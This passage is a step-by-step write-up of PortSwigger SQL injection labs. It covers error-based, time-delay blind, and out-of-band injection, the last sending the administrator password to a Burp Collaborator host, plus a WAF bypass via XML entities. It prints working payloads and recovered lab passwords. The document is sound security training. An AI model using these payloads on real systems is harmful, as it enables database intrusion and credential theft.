> This suggests that the query was run properly, but you're still getting an error because it unexpectedly returned more than one row.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/fa6ed402-4ece-4fe0-b8cb-f0200947a99e)

**(f)** Modify the query to return only one row:

- `TrackingId=' AND 1=CAST((SELECT username FROM users LIMIT 1) AS int)--`

> ERROR: invalid input syntax for type integer: "administrator"

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3ebd9415-b9f8-4fab-8a03-3ff46a929a3a)

**(g)** Now that you know that the administrator is the first user in the table, modify the query once again to leak their password:

> `TrackingId=' AND 1=CAST((SELECT password FROM users LIMIT 1) AS int)--`


![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a50a93a1-537a-4af6-a39b-1178cd811723)

- Password Generated : ntvpfj49vdtgstvx6x3f

**(h)** Logging In

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/88d43a70-8bd1-4653-bfde-8261318f5da2)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ec8a6640-2ce1-4b00-b27d-15fb91cd42c6)



***


# LAB - 14
## Blind SQL injection with time delays

- About 

  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. 
  - However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information.
  - To solve the lab, exploit the SQL injection vulnerability to cause a 10 second delay.

**(a)** Visit the front page of the shop, and use Burp Suite to intercept and modify the request containing the TrackingId cookie.

- At Proxy

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0fa838fc-4b50-4cb5-b17f-c24968ca527f)

- After sending to the Intruder

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1bb2f15c-399a-448a-b195-9feb8656b992)

**(b)** Modify the TrackingId cookie, changing it to:

- `TrackingId=x'||pg_sleep(10)--`

> Send it from **Intruder** to the **Repeater**

> Now **Send** it to the **Response**

> It'll take **10 Seconds** to **APPEAR** or **DISPLAY** (**DELAY**)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/167e7ef4-9267-4abb-b398-bd46be6917a7)

> **SOLVED**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/4d0b36c2-1e2d-49df-a81f-1f3d153cfe0c)



***


# LAB - 15
## Blind SQL injection with time delays and information retrieval

- About 

  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The results of the SQL query are not returned, and the application does not respond any differently based on whether the query returns any rows or causes an error. 
  - However, since the query is executed synchronously, it is possible to trigger conditional time delays to infer information.
  - The database contains a different table called users, with columns called username and password. 
  - You need to exploit the blind SQL injection vulnerability to find out the password of the administrator user.
  - To solve the lab, log in as the administrator user.

**(a)** TrackingID

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f887295d-b66d-4388-9fd0-a10b6ed2450d)

**(b)**  Modifying the request containing TrackingID

- `TrackingId=x'%3BSELECT+CASE+WHEN+(1=1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--`

> We will observe that we got the Response **after 10 Seconds** (It **had Time Delay**)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3b300bd9-ca4e-40b9-afee-0157eaccac4c)

**(b)**  Modifying the request containing **TrackingID**

- `TrackingId=x'%3BSELECT+CASE+WHEN+(1=2)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END--`

> We will observe that we got the Response **immediately** (It had **NO Time Delay**)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e791c788-5f83-42d0-815a-72354105eeef)

> A single Boolean condition can change the Response. 

**(c)** Conforming whether there's a User called Administrator

- `TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

> If it's True, it takes 10 Seconds to Respond.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2d08d5ea-ea78-4a96-974d-9372b2a34abc)

**(d)** Determining the Characters in the Password

- `TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>1)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`
- It takes **10 Seconds** to Respond

> If it's true, then the Response takes 10 Seconds to respond.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f66f845e-2b58-45a2-bc54-643ca2cad5bf)

- Keep Sending until the condition satisfies

`TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>2)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

`TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>3)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

`.`
`.`
`.`

> During the 20th Trial, we get the Response Immediately.

- `TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+LENGTH(password)>20)+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/331eb316-b737-4ca1-b9a8-8a22a9a87504)

- So, that means the Length of the password is 20 Characters.

**(e)** Burp Intruder

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/89353762-3f57-4ef1-8b3a-40a1644b2272)

- Payload settings

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/20d2ece8-5a80-4223-90e7-4745b50dffd9)

- Starting the Attack

> We will observe that there will be 10 seconds delay for each outcome until 20th iteration, after the 20th iteration we will get immediate response.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e9b7d501-a26d-494d-b7a5-70e714251abf)

**(f)** Change the TrackingID 

- `TrackingId=x'%3BSELECT+CASE+WHEN+(username='administrator'+AND+SUBSTRING(password,1,1)='§a§')+THEN+pg_sleep(10)+ELSE+pg_sleep(0)+END+FROM+users--`

- Characters are the ones which take 10 Seconds time to appear (other characters appear immediately)

> 1st Character : **4**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e7ae199b-61c3-46c7-9be7-0f323931ff5a)

> 2nd Character : **b**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e5bcdd25-519a-4f85-b9be-f4a75a7829ce)

> 3rd Character : **i**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0b51079c-1b2c-4364-96d9-6c76c94c6398)

> 4th Character : **4**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/86d6d8ad-62f6-4646-a12e-892ff559d13d)

> 5th Character : **z**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/bf9e1b9c-5b13-48e1-b03d-dd558c0c4642)

> 6th Character : **m**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/7a5b1fea-92d0-48db-b312-3b6c6359fa3f)

> 7th Character : **9**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d522483b-a68b-4305-bec7-cf3cd00a81af)

> 8th Character : **2**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d3af8669-dff7-4452-b8d4-b46667a41b71)

> 9th Character : **j**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9ca3b355-db2f-45b2-838d-28c43ad4d708)

> 10th Character : **e**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/28eb08cb-22a0-4ad4-b121-526fa5c01ace)

> 11th Character : **z**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e21b63d9-a662-4de9-8a4c-556208ca0f57)

> 12th Character : **y**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8d807227-1032-43bf-bed5-2010178d2ba8)

> 13th Character : **j**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/b7d6b99a-bd78-4946-bddf-db436ed00a2a)

> 14th Character : **z**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/c722a185-26a1-43d4-929d-55999d750727)

> 15th Character : **s**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/3760d2fb-9536-4e2c-a959-e0184608be5e)

> 16th Character : **s**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/2811812a-650b-4e61-94dc-d5273e4714eb)

> 17th Character : **y**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d230c202-ab74-4c35-9100-547236666256)

> 18th Character : **e**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/46588932-e359-4b1d-82b0-ddf7e0182a95)

> 19th Character : **3**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/442c1115-23ee-4ff3-ab50-70ac64669f18)

> 20th Character : **e**

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0ea21e3c-d715-4063-ae74-f92c531de8b9)

- PASSWORD FORMED : **4bi4zm92jezyjzssye3e**

**(f)** Logging In

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/77fdd7c8-4af7-4a40-97c7-d2fed9143fdc)

> SOLVED

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0af43e4b-1c59-4fbd-ad0d-672c8f8375c7)



***


# LAB - 16
## Blind SQL injection with out-of-band interaction

- About 

  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The SQL query is executed asynchronously and has no effect on the application's response. 
  - However, you can trigger out-of-band interactions with an external domain.
  - To solve the lab, exploit the SQL injection vulnerability to cause a DNS lookup to Burp Collaborator.

**(a)** TrackingID

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8da85571-363c-4813-9459-279e1ba4339f)

**(b)** Modifying TrackingID

- `TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/17d56e1b-6ea9-4309-ade4-510346bbe671)

> **Right-click** and select `Insert Collaborator payload` to insert a **Burp Collaborator** subdomain where indicated in the modified `TrackingId` cookie.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/07bf166d-9558-4151-a311-0d796c9db7a5)


![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d1b97366-3ab6-4b1c-8087-495f82feaacd)

> SOLVED

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1061bbb7-c76b-4605-81ee-7bd4c51b35f0)


***


# LAB - 17
## Blind SQL injection with out-of-band data exfiltration

- About 

  - The application uses a tracking cookie for analytics, and performs a SQL query containing the value of the submitted cookie.
  - The SQL query is executed asynchronously and has no effect on the application's response. 
  - However, you can trigger out-of-band interactions with an external domain.
  - The database contains a different table called **users**, with columns called **username** and **password**. 
  - You need to exploit the blind SQL injection vulnerability to find out the **password** of the administrator **user**.
  - To solve the lab, log in as the **administrator** user.

**(a)** TrackingID

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/ae41580f-daad-4cb2-865f-f9971c2cc9a2)

**(b)** Modify the TrackingID

- Changing it to a payload that will leak the administrator's password in an interaction with the Collaborator server. 
- For example, you can combine SQL injection with basic [XXE](https://portswigger.net/web-security/xxe) techniques.

- `TrackingId=x'+UNION+SELECT+EXTRACTVALUE(xmltype('<%3fxml+version%3d"1.0"+encoding%3d"UTF-8"%3f><!DOCTYPE+root+[+<!ENTITY+%25+remote+SYSTEM+"http%3a//'||(SELECT+password+FROM+users+WHERE+username%3d'administrator')||'.BURP-COLLABORATOR-SUBDOMAIN/">+%25remote%3b]>'),'/l')+FROM+dual--`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/a6b3703b-47c7-4571-8df9-4ca332e7b207)

> **Right-click** and select `Insert Collaborator payload` to insert a **Burp Collaborator** subdomain where indicated in the modified `TrackingId` cookie.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1cbbd94c-e77a-4e4b-b72e-2e1377f4c2ff)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/062e413a-45d7-4b50-8815-95742e1a6c6f)

- Go to the `Collaborator tab`, and click `Poll now`. 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e2a59a5b-0a6c-40f7-95f9-c44d15b29ea4)

- If you don't see any interactions listed, wait a few seconds and try again, since the server-side query is executed asynchronously.

- You should see some `DNS` and `HTTP` interactions that were initiated by the application as the result of your payload. 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/f02fa9bd-a455-4236-b2f9-7674ddc4f9ca)

- The **password** of the `administrator` user should appear in the subdomain of the interaction, and you can view this within the `Collaborator tab`.

- For **DNS** interactions, the full domain name that was looked up is shown in the `Description tab`. 

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d76d0038-23d6-4e3e-8e21-a7762a9b5a40)

- For **HTTP** interactions, the full domain name is shown in the Host header in the Request to `Collaborator tab`.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d9edb5aa-125b-4483-b52e-767f01563624)

- In the browser, click `My account` to open the login page. 

- Use the password to log in as the `administrator` user.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/54f6cc0d-00b2-487a-a939-0bf263da6e14)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/1010c019-0a6b-47a1-92b2-f7f077091437)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/56afc8b1-dec9-4684-ab9f-24b8d2eb2bc7)

> SOLVED



***


# LAB - 18
## SQL Injection with filter bypass via XML encoding

- About 

  - This lab contains a SQL injection vulnerability in its stock check feature. 
  - The results from the query are returned in the application's response, so you can use a UNION attack to retrieve data from other tables.
  - The database contains a users table, which contains the usernames and passwords of registered users. 
  - To solve the lab, perform a SQL injection attack to retrieve the admin user's credentials, then log in to their account.

**(a)** Open Burp Suite

- Follow the Steps :
    
  - Open **Burp Suite**
  - Open Browser
  - **Paste** the link in the Default Brower opened
  - In the Default Browser opened, go to the **Product** (Select the `View Details`)
  - Turn ON : `INTERCEPT`
  - Click : `CHECK STOCK`

> Observe that the stock check feature sends the productId and storeId to the application in XML format.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/818f1672-8109-4a4a-b1ff-c6812c1f82d5)

- Send the `POST /product/stock` request to **Burp Repeater**.

  - Right Click > Sent to Repeater
  - Send

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/64ce4ff6-f7d4-49db-824b-d5f22a131ee2)



**(b)** Burp Repeater

 - Probe the `storeId` to see whether your input is evaluated. 
 - For example, try replacing the ID with mathematical expressions that evaluate to other potential IDs

 - `<storeId>1+1</storeId>`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/9dcc42c2-1ba6-4781-8aac-6ce6ee2a0829)

> Observe that the input appears to be evaluated by the application, returning the stock for different stores.

**(c)** Determining the number of columns returned by the original query

- By appending a UNION SELECT statement to the original store ID

  - `<storeId>1 UNION SELECT NULL</storeId>`
 
![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/8c5d0dd6-6396-43bf-8904-45c6e045f2c0)

> Observe that your request has been blocked due to being flagged as a potential attack.

**(d)** Obfuscating payload using XML entities

- Highlight your Input > Right-click > Extensions > Hackvertor > Encode > dec_entities/hex_entities.

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/0bab7978-4f4a-4307-a038-c59b32a12bb9)

- `<storeId><@hex_entities>1 UNION SELECT username || '~' || password FROM users<@/hex_entities></storeId>`

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/e01d85b6-9447-405f-a951-93dc1d29e4df)

**(e)** Logging In to their Accounts

> username ~ password

- Credentials :

  - carlos ~ vg5ziyj5vgq59mpjtq2j

  - administrator ~ rdxwmpheiisakm0evnkd

  - wiener ~ y4gbezbjt0fngtgxt3mi

- Administrator

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/d1c701c0-02df-46ca-af1c-69122c0b7b59)

![image](https://github.com/NANDITHA90/PortSwigger-LABS/assets/85455463/603663c2-726e-4071-878c-dea75dbde0c5)













